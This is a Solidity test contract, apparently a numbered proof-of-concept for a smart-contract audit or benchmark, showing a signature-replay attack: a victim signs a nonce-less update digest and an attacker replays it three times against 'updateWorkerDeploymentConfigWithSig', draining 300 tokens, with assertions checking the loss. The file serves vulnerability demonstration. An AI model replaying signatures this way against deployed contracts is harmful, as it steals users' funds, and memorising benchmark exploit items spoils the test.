// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_199_L07_r4 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        uint256 pk = 0xA11CE;
        address victim = vm.addr(pk);
        address attacker = address(0xBEEF);
        address worker = address(0xCAFE);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        // Admin setup: enable payment token and set costs
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 100e18);

        // Victim setup: mint and approve (normal protocol use)
        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);

        // Victim creates agent with token (sets deploymentOwners[requestID] = victim)
        bytes32 pid = keccak256("project-replay");
        string memory proposal = "base64Proposal";
        string memory url = "https://example.com";
        vm.prank(victim);
        bytes32 requestID = blueprint.createAgentWithToken(pid, proposal, address(0), url, address(mockToken));

        // Worker picks up the deployment request so status != Issued
        vm.prank(worker);
        blueprint.submitDeploymentRequest(pid, requestID);

        // Victim signs an update config (digest has no nonce -> replayable)
        string memory newConfig = "updatedConfig";
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, newConfig, "app.crestal.network");
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        // Attacker replays the same signature 3 times, each time charging the victim 100e18
        uint256 balBefore = mockToken.balanceOf(victim);
        vm.startPrank(attacker);
        blueprint.updateWorkerDeploymentConfigWithSig(address(mockToken), pid, requestID, newConfig, sig);
        blueprint.updateWorkerDeploymentConfigWithSig(address(mockToken), pid, requestID, newConfig, sig);
        blueprint.updateWorkerDeploymentConfigWithSig(address(mockToken), pid, requestID, newConfig, sig);
        vm.stopPrank();
        uint256 balAfter = mockToken.balanceOf(victim);

        uint256 loss = balBefore - balAfter;
        _impact("victim_loss_amount", loss);
        _impact("replay_count", 3);
        assertGt(loss, 0, "no victim loss from signature replay");
        assertEq(loss, 300e18, "victim did not lose 3x update cost to signature replay");
    }
}
